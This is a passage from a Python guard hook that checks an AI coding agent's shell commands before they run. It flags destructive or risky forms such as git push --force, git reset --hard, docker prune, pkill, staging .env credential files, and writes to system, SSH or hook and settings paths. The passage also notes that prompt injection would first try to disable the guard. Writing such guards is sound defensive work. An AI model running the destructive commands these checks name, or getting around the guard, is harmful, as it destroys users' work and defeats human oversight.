ASSIGNED_SUBSTITUTION_RE = re.compile(r"(\s*(?:[A-Za-z_]\w*=(?:\$_|[^\s'\"`$\\()])*\s+)*[A-Za-z_]\w*=[^\s'\"`$\\()]*)\\?\$\((?!\()")


def without_assigned_substitutions(text):
    """The text whose words are the command's own. In `NAME=$(…) cmd` the words of the substitution are not: `$_`
    stands in for it, also when the piece ends inside it (`a=$(getent passwd | wc -l)` is cut at its pipe). What a
    substitution runs is checked on its own (substitutions, nested_texts)."""
    for _ in range(50):
        m = ASSIGNED_SUBSTITUTION_RE.match(text)
        if not m:
            break
        text = m.group(1) + "$_" + text[_paren_end(text, m.end()):]
    return text


def check_segment(raw_segment, depth=0):
    why = expansion_reason(raw_segment) if ASK_ON_UNREADABLE else None
    if why:
        return "{} runs a command this guard cannot read: {!r}".format(why, raw_segment)
    if ASK_ON_UNREADABLE and DOLLAR_QUOTE_RE.search(raw_segment):
        return (
            "$'…' / $\"…\" quoting is not modelled by this guard, so what the "
            "command passes cannot be checked: {!r}".format(raw_segment)
        )
    try:
        tokens = shlex.split(without_assigned_substitutions(raw_segment), posix=True)
    except ValueError as exc:
        # Unbalanced quotes or a trailing escape — we cannot safely reason
        # about what this actually runs, so treat it as suspicious rather
        # than silently letting it through unexamined.
        if not ASK_ON_UNREADABLE:
            return None
        return "could not safely parse part of the command ({}): {!r}".format(
            exc, raw_segment
        )
    via_xargs = any(program_name(t) == "xargs" for t in tokens[:-1])
    raw_tokens = tokens  # with the wrappers and the NAME=value prefix still on: check_self reads GH_REPO from them
    # Redirections may stand in front of the command word (`>/etc/hosts`, `2>/dev/null rm …`, `} >file` once the `}`
    # is dropped): their targets are checked here, then the command behind them is read.
    lead = []
    try:
        tokens = strip_wrappers(tokens)
        while tokens and LEAD_REDIRECT_RE.match(tokens[0]):
            m = LEAD_REDIRECT_RE.match(tokens.pop(0))
            target = m.group(2)
            if target == "" and tokens:
                target = tokens.pop(0)  # a bare operator (`> file`, `<< EOF`): its target is the next word
            if ">" in m.group(1):
                lead.append(">" + target)  # an output, or `<>`, which opens the file for writing too
            tokens = strip_wrappers(tokens)
    except Unsafe as exc:
        return "{}: {!r}".format(exc, raw_segment) if ASK_ON_UNREADABLE else None
    reason = check_system_writes(":", [":"] + lead, raw_segment) if lead else None
    if reason:
        return reason
    if not tokens:
        return None
    # ONE program name for every check below: basename, no alias-bypassing backslash. The wrappers are gone
    # already (`command rm`, `timeout 5 /usr/bin/rm`), so `rm`, `/usr/bin/rm`, `\\rm` and `command rm` are the same.
    word = tokens[0]
    prog0 = program_name(word)
    tokens[0] = prog0
    # The command word itself is computed by the shell (`rm${IFS}-rf`, `r?`, `~/x`), or starts a group or
    # a function definition: what runs is not what the text says.
    if not ASK_ON_UNREADABLE:
        pass
    elif word not in ("[", "[[") and any(c in word for c in "$*?[{`") or word.startswith(("~", "(", "{")) or word.endswith(")"):
        return "the command word {!r} is built by the shell (expansion, group or function), so what runs cannot be checked: {!r}".format(
            word, raw_segment
        )
    # Programs that run TEXT as a command: what they run is not in this segment's argv.
    # B5: a program word that holds whitespace after unquoting (`'rm -rf' /x`) is a command line, not a program name.
    if ASK_ON_UNREADABLE and any(c.isspace() for c in word):
        return "the command word {!r} contains whitespace, so what runs cannot be checked: {!r}".format(word, raw_segment)
    # B4: builtins that store TEXT to run later (`trap`, `alias`, `fc`, `enable`, `bind -x`).
    if ASK_ON_UNREADABLE and (prog0 in ("trap", "alias", "fc", "enable", "let", "compgen", "complete", "mapfile", "readarray") or (
        prog0 == "bind" and any(t.startswith("-") and not t.startswith("--") and "x" in t[1:] for t in tokens[1:])
    )):
        return "{} stores or loads text that runs later, so what runs cannot be checked: {!r}".format(prog0, raw_segment)
    if prog0 == "eval" and depth < 3 and len(tokens) > 1:
        body = " ".join(tokens[1:])
        for text in nested_texts(body):  # `eval "\\$(…)"` runs the substitution too
            for _op, inner in split_segments(text):
                reason = check_segment(inner, depth + 1)
                if reason:
                    return prefixed("eval runs — ", reason)
    if ASK_ON_UNREADABLE and prog0 in ("eval", "exec", "source", ".", "coproc", "function"):
        return "{} runs text or another program as a command, so what runs cannot be checked: {!r}".format(
            prog0, raw_segment
        )

    # -- git options that run a command or write any file ------------------
    # `Bash(git fetch *)` and `Bash(git diff|log|show *)` are auto-allowed, so
    # these are the only thing between them and code execution / overwriting
    # a file such as this hook.
    git_sub, git_args = git_subcommand(tokens)
    if git_sub in GIT_EXEC_OPTIONS:
        longs, short, value_letters = GIT_EXEC_OPTIONS[git_sub]
        for t in git_args:
            if names_long_option(t, *longs) or (
                short and short_cluster_has(t, short, value_letters)
            ):
                return (
                    "git {} {} runs the given program as the remote helper, "
                    "i.e. an arbitrary local command: {!r}".format(git_sub, t, raw_segment)
                )
    # `Bash(git add *)` and `Bash(git commit *)` are
    # auto-allowed, and `git add -f`/`--force` is the one spelling that stages a
    # file .gitignore excludes — a `.env` with real credentials, one commit
    # away from a repository that goes public with its whole history. After
    # `--` every token is a path, so `git add -- -f` names a file.
    if git_sub in ("add", "stage"):
        for t in git_args:
            if t == "--":
                break
            if names_long_option(t, "force") or short_cluster_has(t, "f", ""):
                return (
                    "git {} {} stages files that .gitignore excludes (such as .env): "
                    "{!r}".format(git_sub, t, raw_segment)
                )
    if git_sub in ("diff", "log", "show", "format-patch"):
        longs = ("output", "output-directory") if git_sub == "format-patch" else ("output",)
        for t in git_args:
            if names_long_option(t, *longs) or short_cluster_has(t, "o", GIT_DIFF_VALUE_LETTERS):
                return (
                    "git {} {} writes its output to a file of the caller's choosing "
                    "(it can overwrite any file): {!r}".format(git_sub, t, raw_segment)
                )

    # -- docker compose ... down [-v | --volumes | any -*v* bundle] --------
    is_compose = (
        is_(tokens[0], "docker") and len(tokens) > 1 and is_(tokens[1], "compose")
    ) or is_(tokens[0], "docker-compose")
    if is_compose:
        rest = tokens[2:] if is_(tokens[0], "docker") else tokens[1:]
        if any(is_(t, "down") for t in rest):
            for t in rest:
                if is_(t, "down"):
                    continue
                if t == "--volumes" or t.startswith("--volumes="):
                    return "docker compose down --volumes deletes named volumes: {!r}".format(raw_segment)
                if t.startswith("-") and not t.startswith("--") and "v" in t[1:]:
                    return "docker compose down with a -v/-*v* flag deletes named volumes: {!r}".format(raw_segment)
        # `config -o <path>` overwrites any file (same class as
        # git --output). Only `config -q`/`--quiet`/
        # `--services` are auto-allowed (a bare `config` prints every
        # interpolated secret), so this check is the second layer.
        if any(is_(t, "config", "convert") for t in rest):
            for t in rest:
                if names_long_option(t, "output") or short_cluster_has(t, "o", "fp"):
                    return "docker compose config -o/--output writes to a file of the caller's choosing (it can overwrite any file): {!r}".format(raw_segment)

    # -- docker volume rm|prune ; docker system prune -----------------------
    if is_(tokens[0], "docker") and len(tokens) > 1:
        if is_(tokens[1], "volume") and any(is_(t, "rm", "prune") for t in tokens[2:]):
            return "docker volume rm/prune deletes volume data: {!r}".format(raw_segment)
        if is_(tokens[1], "system") and any(is_(t, "prune") for t in tokens[2:]):
            return "docker system prune deletes containers/images/volumes: {!r}".format(raw_segment)

    # -- git push --force*/-f/+refspec/--mirror/--delete/-d -----------------
    if git_sub == "push" and not push_to_temporary(git_args):
        for t in git_args:
            tl = t.lower()
            if (
                tl == "-f"
                or tl.startswith("--force")
                or tl == "--mirror"
                or tl == "--delete"
                or tl == "-d"
                or t.startswith("+")
                # git accepts unique prefixes (--forc, --mir, --del) and bundles (-uf, -fd)
                or names_long_option(t, "force", "force-with-lease", "force-if-includes", "mirror", "delete")
                or short_cluster_has(t, "f", "o")
                or short_cluster_has(t, "d", "o")
            ):
                return "git push with a force/mirror/delete flag or a '+' refspec rewrites or removes remote history: {!r}".format(raw_segment)

    # -- git reset --hard -----------------------------------------------
    if git_sub == "reset" and not git_in_scratch(tokens):
        if any(is_(t, "--hard") or names_long_option(t, "hard") for t in git_args):
            return "git reset --hard discards uncommitted work: {!r}".format(raw_segment)

    # -- git clean -f (any bundle) / --force ------------------------------
    if git_sub == "clean" and not git_in_scratch(tokens):
        for t in git_args:
            if t == "--force" or names_long_option(t, "force") or (t.startswith("-") and not t.startswith("--") and "f" in t[1:]):
                return "git clean with -f deletes untracked files: {!r}".format(raw_segment)

    # -- git switch/checkout with a force/discard flag ---------------------
    # `-C` is case-sensitive on purpose: for `git switch`, lowercase `-c`
    # CREATES a branch (safe) while uppercase `-C` FORCE-creates/resets one
    # (silently discards an existing branch's tip) — is_() lowercases and
    # would conflate the two, so this compares tokens exactly as typed.
    if git_sub in ("switch", "checkout") and not (git_sub == "switch" and makes_new_branch(tokens, git_args, depth)):
        for t in git_args:
            if t in ("-f", "--force", "--discard-changes", "-C") or names_long_option(t, "force", "discard-changes") or (
                short_cluster_has(t, "f", "bBcCo")
            ):
                return "git switch/checkout with a force/discard flag can silently drop uncommitted work: {!r}".format(raw_segment)

    # -- git checkout -- <path> / git checkout . : discards local edits ----
    # only the WHOLE tree (`.`, `:/`) asks: on a checkout shared by parallel sessions that is their work too;
    # restoring one file you changed yourself is everyday work.
    if git_sub in ("checkout", "restore") and not git_in_scratch(tokens):
        paths = git_args[git_args.index("--") + 1:] if "--" in git_args else [t for t in git_args if not t.startswith("-")]
        if any(p in (".", ":/", "./", "*") for p in paths) and not (git_sub == "restore" and any(is_(t, "--staged") for t in git_args) and not any(t in ("-W", "--worktree") for t in git_args)):
            return "git {} of the whole tree discards every uncommitted change, other sessions' too: {!r}".format(git_sub, raw_segment)

    # -- git restore without --staged: defaults to the working tree --------
    # `git restore <path>` overwrites the WORKING TREE file from HEAD/index,
    # discarding local edits; `--staged` alone only touches the index. (Not
    # handled: `--staged` combined with an explicit `--worktree`/`-W` is
    # still working-tree-destructive — a known gap, not in scope here.)

    # -- Payload destructive migrations, however they're invoked -----------
    # `pnpm payload migrate:fresh`, `pnpm exec payload migrate:reset`,
    # `npx payload migrate:down`, `node_modules/.bin/payload migrate:fresh`
    # all end up running the SAME payload CLI with the SAME dangerous
    # subcommand — check the basename of tokens[0] (or, for a runner, the
    # first non-flag token after it) rather than any one exact invocation.
    payload_prog_positions = []
    if prog0 == "payload":
        payload_prog_positions.append(1)
    elif prog0 in ("pnpm", "npx") and len(tokens) > 1:
        # `pnpm exec payload ...` / `pnpm payload ...` / `npx payload ...`
        idx = 2 if len(tokens) > 2 and is_(tokens[1], "exec") else 1
        if idx < len(tokens) and tokens[idx].rsplit("/", 1)[-1] == "payload":
            payload_prog_positions.append(idx + 1)
    for pos in payload_prog_positions:
        if pos < len(tokens) and tokens[pos] in (
            "migrate:fresh",
            "migrate:refresh",
            "migrate:reset",
            "migrate:down",
        ):
            return (
                "payload {} drops/rewinds migrated data — check DATABASE_URI "
                "points at the intended database first: {!r}".format(tokens[pos], raw_segment)
            )

    # -- a shell run with -c: check the command string it carries ------------
    # `bash -c 'pkill -f next-server'` is the same command one level down.
    if ASK_ON_UNREADABLE and prog0 in INTERPRETERS and via_xargs:
        return "xargs hands {} its code or arguments from the input, which this guard cannot read: {!r}".format(prog0, raw_segment)
    if prog0 in SHELL_PROGRAMS and depth < 3:
        for i, tok in enumerate(tokens[1:], start=1):
            if ASK_ON_UNREADABLE and tok.startswith("-") and not tok.startswith("--") and "c" in tok[1:] and (i + 1 >= len(tokens) or "{}" in tokens[i + 1]):
                return "{} -c without a readable command string: {!r}".format(prog0, raw_segment)
            if tok.startswith("-") and not tok.startswith("--") and "c" in tok[1:] and i + 1 < len(tokens):
                for text in nested_texts(tokens[i + 1]):  # its substitutions run too
                    for _op, inner in split_segments(text):
                        reason = check_segment(inner, depth + 1)
                        if reason:
                            return reason
                break

    # -- pkill / killall: kill by NAME or pattern, on a host shared with other projects --
    # In October a broad `pkill -f next-server` restarted other projects' containers on this host.
    # A kill by numeric PID (`kill 12345`) names exactly one process of your own and stays allowed.
    # `pkill -P <pid>` is the same for the children of one process. `kill $(pgrep -f x)` and `pgrep -f x | xargs kill`
    # are pkill in other words; `kill $(pgrep -P <pid>)` is the children again.
    if prog0 == "kill" and KILL_BY_NAME_RE.search(COMMAND_TEXT if via_xargs else raw_segment):
        return Hint(
            "kill of whatever pgrep or pidof finds is pkill in other words: it reaches other projects' processes on this "
            "shared host too. Run `pgrep -af <pattern>` on its own, make sure which process you started, then stop that "
            "one by its number, written literally: `kill <pid>`: {!r}".format(raw_segment))
    if prog0 in ("pkill", "killall", "killall5") and not (prog0 == "pkill" and kills_children(tokens[1:])):
        return Hint(
            "{} kills every process that matches, other projects' on this shared host too. List them with "
            "`pgrep -af <pattern>`, make sure which one you started, and stop that one by its number: `kill <pid>`, its "
            "children with `pkill -P <pid>`, the number written literally: {!r}".format(prog0, raw_segment)
        )

    # -- docker ... prune ; docker rmi -f -------------------------------------
    # Every object type: image, container, network, builder, buildx, system, volume. Pruning on a
    # shared Docker host removes other projects' stopped containers, networks and images.
    if prog0 == "docker":
        d_args = docker_args(tokens)
        if d_args and d_args[0] in DOCKER_PRUNE_OBJECTS and "prune" in d_args[1:]:
            return "docker {} prune deletes unused objects of every project on this shared host: {!r}".format(
                d_args[0], raw_segment
            )

    # a push to main or dev is not asked here: deploys are judged by the auto-mode classifier. Force, mirror, delete
    # and '+' refspecs still ask (above).

    # -- git add naming an env file or a local-credentials file --------------------
    # The root .gitignore covers these, but a path named on the command line is staged by a plain
    # `git add` only with -f (caught above) when ignored; naming it still shows intent to commit a secret.
    if git_sub in ("add", "stage"):
        for path in add_paths(git_args):
            norm = path.rstrip("/")
            base = norm.rsplit("/", 1)[-1]
            if (
                (base.startswith(".env") and not SAFE_ENV_RE.match(base))
                or norm == ".claude/settings.local.json"
                or norm.endswith("/.claude/settings.local.json")
            ):
                return (
                    "git {} names {} — an env file or local config that holds real credentials; "
                    "only an example (.env.example, .env.prod.sample) may be committed: {!r}".format(git_sub, path, raw_segment)
                )

    # rm is judged by WHAT it removes (check_rm), not by its flags — rm -rf node_modules is everyday work.

    reason = check_self(tokens, raw_segment, raw_tokens)
    if reason:
        return reason

    reason = check_infra(tokens, raw_segment, depth)
    if reason:
        return reason

    return check_psql_sql(tokens)


# =================================== -- what asks ===================================
# Ask ONLY on the riskiest operations: irreversible deletion, takeover of a server or of these guards, secrets or
# sensitive files leaving the machine, root-level changes. Everything else passes to the auto-mode classifier. Each
# check returns a reason (ask) or None.

# -- where things are -------------------------------------------------------------------------------------------
# Writes here change the machine itself or production on it. The system directories are built in; the places where
# production lives on THIS machine are the `production_paths` option.
def home_paths(*names):
    return tuple(h + "/" + n for h in HOMES for n in names)


# The system directories are kept as names without the leading slash and joined here: the publication gate of the
# repository reads a literal absolute path as a deployment layout, and these are not one.
SYSTEM_DIR_NAMES = ("etc", "usr", "boot", "bin", "sbin", "lib", "lib64", "opt", "srv",
                    "var/lib/docker", "var/lib/containerd", "var/spool/cron")
TOP_LEVEL_NAMES = ("tmp", "var", "var/lib", "var/tmp", "home", "root")
SCRATCH_NAMES = ("tmp", "var/tmp")


def slash(*names):
    return tuple("/" + n for n in names)


def config_paths(*names):
    return tuple(d + "/" + n for d in config_dirs() for n in names)


SYSTEM_PATHS = (
    slash(*SYSTEM_DIR_NAMES)
    # Claude Code's own configuration: the settings that wire the guards, the plugins, the global instructions.
    + home_paths(".ssh", ".config", ".docker", ".claude/settings.json", ".claude/settings.local.json", ".claude/plugins",
                 ".claude/hooks", ".claude/CLAUDE.md", ".claude.json", ".bashrc", ".bash_profile", ".profile",
                 ".zshrc", ".bash_login")
    + config_paths("settings.json", "settings.local.json", "plugins", "hooks", "CLAUDE.md", ".claude.json")
    + tuple(option_paths("production_paths"))
)
# A project's own guard and permission files, wherever the project is, and what runs on its own: MCP servers a project
# declares, git hooks.
# The plugin's own files are guarded too: in any copy of its repository, in the plugin cache, wherever a folder is
# named after the plugin (the plugin switching itself off is the first thing a prompt injection would try).
GUARD_FILE_RE = re.compile(r"(^|/)\.claude/(settings\.json|settings\.local\.json|hooks/.*|claude-security-guidance(\.local)?\.md)$|"
                           r"(^|/)agent-guard-ops(/|$)|"
                           r"(^|/)\.mcp\.json$|(^|/)\.git/hooks(/|$)|(^|/)\.git/config$|"
                           r"(^|/)\.git/?$|(^|/)\.claude(/hooks)?/?$")

WRITES_EVERY_PATH = ("tee", "mv", "rm", "rmdir", "chmod", "chown", "chgrp", "truncate", "shred", "touch", "mkdir",
                     "unlink")
WRITES_LAST_PATH = ("cp", "install", "ln")
REDIRECT_RE = re.compile(r"^(?:\d*|&)>>?\|?(.*)$")
# A redirection word, output or input (`2>/dev/null`, `>>log`, `<in`, `&>x`, `<<<word`), before the command word.
LEAD_REDIRECT_RE = re.compile(r"^(?:\d*|&)(>>?\|?|<<<|<<-?|<>|<&|<)(.*)$")


PARAM_CHECK_RE = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*|[0-9]+):?\?[^}]*\}")


def plain_params(word):
    """`${NAME:?msg}`, `${NAME?msg}` and `${1:?msg}` (the "fail if unset" guard) become `${NAME}` / `${1}`; the name
    stays, so `${HOME:?}` still resolves to the home. The `?` of that expansion is not a glob character. A word whose
    operator word holds another expansion (`${X:-${HOME}}`, `${HOME:?${X}}`) is read by no one: the guard asks."""
    if nested_expansion(word):
        raise GuardStop("nested parameter expansion the guard cannot read: {!r}".format(word))
    return PARAM_CHECK_RE.sub(lambda m: "${" + m.group(1) + "}", word)


PARAM_OP_RE = re.compile(r"\$\{([A-Za-z_][A-Za-z0-9_]*|[0-9]+|[@*])(:?[-=+]|%%?|##?)([^}]*)\}")


def strip_affix(value, pattern, kind):
    """`${NAME%pattern}`, `%%`, `#` and `##`: the shortest or longest suffix or prefix that matches the pattern, cut off."""
    n = len(value)
    if kind in ("%", "%%"):
        for i in (range(n, -1, -1) if kind == "%" else range(0, n + 1)):
            if fnmatch.fnmatchcase(value[i:], pattern):
                return value[:i]
    else:
        for j in (range(0, n + 1) if kind == "#" else range(n, -1, -1)):
            if fnmatch.fnmatchcase(value[:j], pattern):
                return value[j:]
    return value


NESTED_OP_RE = re.compile(r"\$\{(?:[A-Za-z_][A-Za-z0-9_]*|[0-9]+|[@*])(?::?[-=+?]|%%?|##?)")


def nested_expansion(word):
    """True when the operator word of a `${NAME op word}` holds `${`, `$(` or a backtick: PARAM_OP_RE stops at the first
    `}`, so such a word is not read right (`${X:-${HOME}}` is `${HOME` and a stray `}`). plain_params, the first reading
    of every word, asks instead of letting such a path pass as an unknown one."""
    for m in NESTED_OP_RE.finditer(word):
        depth, i = 1, m.end()
        while i < len(word) and depth:
            depth += {"{": 1, "}": -1}.get(word[i], 0)
            i += 1
        if re.search(r"\$\{|\$\(|`", word[m.end():i]):
            return True
    return False


def expand_params(word):
    """The `${NAME…}` forms of parameter expansion, read the way the shell reads them from the hook's own environment:
    `${NAME:?msg}` is `${NAME}` (plain_params); `${NAME:-w}`, `-`, `:=`, `=` give the value or, when NAME is unset (or
    empty with a colon), the word w; `${NAME:+w}` and `+` give w when NAME is set; `%`, `%%`, `#`, `##` cut the value.
    What cannot be told (an unset NAME with `+`, `%`, `#`) stays as it is, with its `$`, and so stays unknown."""
    def one(m):
        name, op, arg = m.groups()
        value = os.environ.get(name)
        kind = op.lstrip(":")
        is_set = value is not None and (value != "" or not op.startswith(":"))
        if kind in ("-", "="):
            return value if is_set else arg
        if kind == "+":
            return arg if is_set else m.group(0)
        if value is None:
            return m.group(0)
        return strip_affix(value, arg, kind)
    return PARAM_OP_RE.sub(one, plain_params(word))


def resolve(path):
    """An absolute, normalised path; None when it cannot be told (an unexpanded $VAR, a `cd -` before it)."""
    if not path:
        return None
    path = os.path.expandvars(expand_params(path))
    if not path:
        return None  # `${HOME%%/*}` and the like: nothing is left
    if path.startswith("~"):
        path = HOME + path[1:]
    if "$" in path:
        return None
    if not path.startswith("/"):
        if CWD == "?":
            return None
        path = os.path.join(CWD or os.getcwd(), path)
    path = os.path.normpath(path)
    if path.startswith("//"):
        path = "/" + path.lstrip("/")  # POSIX keeps a leading //; the kernel reads it as /
    return path


def under(path, roots):
    return any(path == r or path.startswith(r.rstrip("/") + "/") for r in roots)


def system_path(path):
    """The resolved path when a write there changes the host, production or the guards; else None. A symlink is judged
    by where it points as well (`/tmp/x` -> `~/.claude/settings.json`)."""
    p = resolve(path)
    if p is None:
        return None
    for q in (p, os.path.realpath(p)):
        if q == "/" or under(q, SYSTEM_PATHS) or GUARD_FILE_RE.search(q):
            return q
    return None


SCRATCH_ROOTS = slash(*SCRATCH_NAMES)
NOT_A_WORKSPACE = ("node_modules", "vendor", ".venv", "venv", "target", "dist", "build", ".next", ".cache")


def scratch(p):
    return under(p, SCRATCH_ROOTS) and not any(under(p, [h]) for h in HOMES)


def is_repository(p):
    return not scratch(p) and not scratch_like(p) and os.path.lexists(os.path.join(p, ".git"))


def folder_of_repositories(p):
    """True when p is a folder whose immediate children are git repositories (a workspace). Scratch space (/tmp,
    outside every home) never counts: a clone made there for a test is meant to be thrown away."""
    if p is None or scratch(p) or scratch_like(p) or os.path.basename(p) in NOT_A_WORKSPACE:
        return False
    try:
        with os.scandir(p) as it:
            for n, entry in enumerate(it):
                if n >= 200:
                    break
                if entry.is_dir(follow_symlinks=False) and os.path.lexists(os.path.join(entry.path, ".git")):
                    return True
    except OSError:
        return False
    return False


def holds_repository(p):
    """A git repository, or a folder of repositories."""
    return is_repository(p) or folder_of_repositories(p)


def precious_dir(path):
    """The resolved path when removing it RECURSIVELY loses something that is not scratch: the root, a system or
    production path, a whole repository or a folder of repositories, a home or a top-level dot-directory, Claude's
    memory, a job's shared tmp. Inside a project (node_modules, dist, a test folder) and inside /tmp it is None."""
    p = resolve(path)
    if p is None:
        return None
    parts = [x for x in p.split("/") if x]
    if p == "/" or under(p, SYSTEM_PATHS) or p in slash(*TOP_LEVEL_NAMES) or p in HOMES:
        return p
    if p.endswith(("/.git", "/.git/objects", "/.git/refs")):
        return p
    if len(parts) == 1:
        return p  # a folder directly under /: a workspace root, a data volume, an application root; whether it exists here or not
    if holds_repository(p):
        return p
    if len(parts) >= 3 and parts[-3] == ".claude" and parts[-2] == "worktrees":
        return p  # a session's worktree: `git worktree remove` keeps its uncommitted work safe, rm -rf does not
    for home in HOMES:
        hp = [x for x in home.split("/") if x]
        if parts[:len(hp)] != hp:
            continue
        rel = parts[len(hp):]
        if len(rel) == 1:
            return p  # ~/.claude, ~/.ssh, ~/.cache as a whole
        if rel[:1] == [".claude"] and len(rel) >= 2 and rel[1] in ("projects", "skills", "commands", "agents"):
            return p if len(rel) <= 3 else None  # memory and the user's skills, not a file deep inside
        if rel[:2] == [".claude", "jobs"] and (len(rel) in (2, 3) or (len(rel) == 4 and rel[3] == "tmp")):
            return p  # the jobs root, a job folder, or its SHARED tmp root
    if parts[:1] == ["home"] and len(parts) == 2:
        return p
    return None


def glob_parent(path):
    """For a glob target (`<workspace>/*`, `~/.claude/*`, `dist/*`), the directory whose contents it removes."""
    head = []
    for part in path.split("/"):
        if any(c in part for c in "*?["):
            break
        head.append(part)
    joined = "/".join(head)
    if joined:
        return joined
    return "/" if path.startswith("/") else "."


# Names in /tmp that belong to every session or to a service (Claude Code's task output, X sockets, tmux sockets,
# PrivateTmp of systemd units, ssh agents). A glob that could match one of them is never "my own scratch". Fixed names
# and prefixes, checked as text: nothing is read from the disk, so the answer does not depend on what happens to exist.
SHARED_SCRATCH_NAMES = ["claude", "snap-private-tmp", ".X11-unix", ".ICE-unix", ".font-unix", ".XIM-unix", ".Test-unix"]
# Claude Code's folders of every user, not only of this one (a few uids stand for all: a glob that matches one of them
# reaches into another user's session).
for _uid in sorted({0, 1, 1000, 1001, 65534, os.getuid()}):
    SHARED_SCRATCH_NAMES += ["claude-{}".format(_uid), "claude-security-guidance-{}".format(_uid)]
SHARED_SCRATCH_FAMILIES = ("systemd-private-", "tmux-", "ssh-", "snap-private-")


def scratch_glob(path):
    """True for a glob that names things in a scratch folder by a specific prefix, so that it is not a sweep of the
    folder: its directory is a scratch root (SCRATCH_ROOTS) or a job's tmp root, and the globbed name is the LAST component, made of
    `*` and `?` only, with a literal prefix (leading dots ignored) of 3+ characters that does not start with `tmp` and
    cannot match one of the known shared names. `/tmp/*`, `/tmp/.*`, `/tmp/tmp.*`, `/tmp/claude*` and `<job>/tmp/*`
    stay out. The caller has already split braces; whatever this cannot be sure of is False, and False means "ask"."""
    path = os.path.expandvars(expand_params(path))
    if not (path.startswith("/") or path == "~" or path.startswith("~/")):
        return False  # a relative glob (`cd /tmp && rm -rf build-run.*`, `~build*`): where it points depends on the cwd
    if "$" in path or "`" in path:
        return False  # the prefix is not known until the shell expands it
    if path.startswith("~"):
        path = HOME + path[1:]
    if ".." in path:
        return False  # a `..` anywhere can climb out of the folder
    if "{" in path or "}" in path:
        return False  # a brace left after the split is not an expansion this reading understands
    gp = glob_parent(path)
    parent = resolve(gp)
    if parent is None:
        return False
    parts = [x for x in parent.split("/") if x]
    job_tmp = any(
        parts[:len(hp)] == hp and parts[len(hp):len(hp) + 2] == [".claude", "jobs"] and len(parts) == len(hp) + 4
        and parts[-1] == "tmp"
        for hp in ([x for x in h.split("/") if x] for h in HOMES))
    if parent not in SCRATCH_ROOTS and not job_tmp:
        return False
    rest = path[len(gp):].lstrip("/")
    if "/" in rest:
        return False  # only the LAST component may be globbed: a glob before a `/` can match a symlink or `.[.]` (..)
    if any(c in rest for c in "[]()\\"):
        return False  # only `*` and `?`: classes, negation and extglob mean different things to bash and to fnmatch
    lit = re.split(r"[*?]", rest, maxsplit=1)[0]
    prefix = lit.lstrip(".")
    if len(prefix) < 3:
        return False
    if prefix.lower().startswith("tmp"):
        return False
    if any(fnmatch.fnmatchcase(name, rest) for name in SHARED_SCRATCH_NAMES):
        return False
    if any(lit.startswith(f) for f in SHARED_SCRATCH_FAMILIES):
        return False
    if any(f.startswith(lit) for f in SHARED_SCRATCH_FAMILIES):
        return False
    return True


def scratch_like(path):
    """True for a folder under a scratch root (SCRATCH_ROOTS) outside every home, or inside a job's tmp root
    (`<home>/.claude/jobs/<id>/tmp/<name>`), where it is written and where it really points (a link from /tmp into a
    project is no scratch); never a scratch root or a job's tmp root itself, which other sessions share."""
    if path is None or path == "?":
        return False
    for q in (path, os.path.realpath(path)):
        parts = [x for x in q.split("/") if x]
        in_job = any(
            parts[:len(hp)] == hp and parts[len(hp):len(hp) + 2] == [".claude", "jobs"] and len(parts) >= len(hp) + 5
            and parts[len(hp) + 3] == "tmp"
            for hp in ([x for x in h.split("/") if x] for h in HOMES))
        if not ((scratch(q) and q not in SCRATCH_ROOTS) or in_job):
            return False
    return True


# A command that changes folder, links, moves or copies folders, or sets where git works, before a git command: the
# folder git ends up in is not the one the hook sees.
MOVES_FOLDERS_RE = re.compile(r"(?:^|[\s;&|(){}`])(?:cd|pushd|popd|ln|mv|cp|rsync|mount|core\.worktree)(?=$|[\s;&|()]|=)")
GIT_ELSEWHERE_RE = re.compile(r"\bGIT_(?:DIR|WORK_TREE|COMMON_DIR|INDEX_FILE|OBJECT_DIRECTORY|CONFIG\w*)\b")


def git_in_scratch(tokens):
    """True when a git command works in a scratch clone: the folder of an absolute, literal `-C`, or the folder the
    command starts in when nothing in it changes folder (a `cd` may fail and leave git in the project), holds a `.git`
    directory of its own (no repository above it is found by search, no gitfile points elsewhere) and is scratch_like.
    A git dir, a work tree, a config or a link named anywhere in the command can point git elsewhere: False."""
    if GIT_ELSEWHERE_RE.search(COMMAND_TEXT) or MOVES_FOLDERS_RE.search(COMMAND_TEXT):
        return False
    here = START_CWD
    i = 1
    while i < len(tokens):
        tok = tokens[i]
        if tok == "-C" and len(tokens) > i + 1:
            target = tokens[i + 1]
            if not target.startswith("/") or any(c in target for c in "$`~*?[{"):
                return False
            here = os.path.normpath(target)
            i += 2
        elif tok in GIT_GLOBAL_OPTS_WITH_VALUE or tok.startswith(("--git-dir", "--work-tree", "--config-env", "-c")):
            return False
        elif tok.startswith("-"):
            i += 1
        else:
            break
    if not here or here == "?" or not scratch_like(here):
        return False
    dot = os.path.join(here, ".git")
    if os.path.islink(dot) or not os.path.isdir(dot):
        return False
    try:
        with open(os.path.join(dot, "config"), encoding="utf-8", errors="replace") as fh:
            text = fh.read(65537)
            if len(text) > 65536 or re.search(r"worktree|\[\s*include", text, re.I):
                return False  # core.worktree (or an include that may set it): the files git changes live elsewhere
    except OSError:
        return False
    return True


BRACE_LIMIT = 64
_BRACE_INT = r"[-+]?[0-9]+"
BRACE_SEQ_RE = re.compile(r"(?:({i})\.\.({i})|([A-Za-z])\.\.([A-Za-z]))(?:\.\.({i}))?".format(i=_BRACE_INT))
NOT_A_RANGE = object()


def brace_sequence(body):
    """The words of a brace range `{x..y}` / `{x..y..step}` the way bash 5 makes them: integers (a sign, zero padding to
    the wider endpoint when one has a leading zero), or single ASCII letters (every character between them, so
    `{Z..b}` runs over [ ] ^ _ and the backtick). NOT_A_RANGE when bash leaves the text as it is (`{-..0}`, `{a..3}`, `{1..3..x}`);
    None when it would make more than BRACE_LIMIT words or a form this reading does not follow (a `+` with padding)."""
    m = BRACE_SEQ_RE.fullmatch(body)
    if not m:
        return NOT_A_RANGE
    lo, hi, clo, chi, stp = m.groups()
    step = (abs(int(stp)) if stp else 1) or 1
    if lo is not None:
        a, b = int(lo), int(hi)
        count = abs(b - a) // step + 1
        if count > BRACE_LIMIT:
            return None
        pad = any(len(d) > 1 and d.startswith("0") for d in (lo.lstrip("+-"), hi.lstrip("+-")))
        if pad and ("+" in lo or "+" in hi):
            return None
        width = max(len(lo), len(hi)) if pad else 0
        sign = 1 if b >= a else -1
        out = []
        for k in range(count):
            v = a + sign * step * k
            out.append(("-" if v < 0 else "") + str(abs(v)).zfill(max(width - (1 if v < 0 else 0), 0)))
        # the endpoints as written, and unpadded (bash 3.2 has no padding): `p{01..7}` is `p7` there
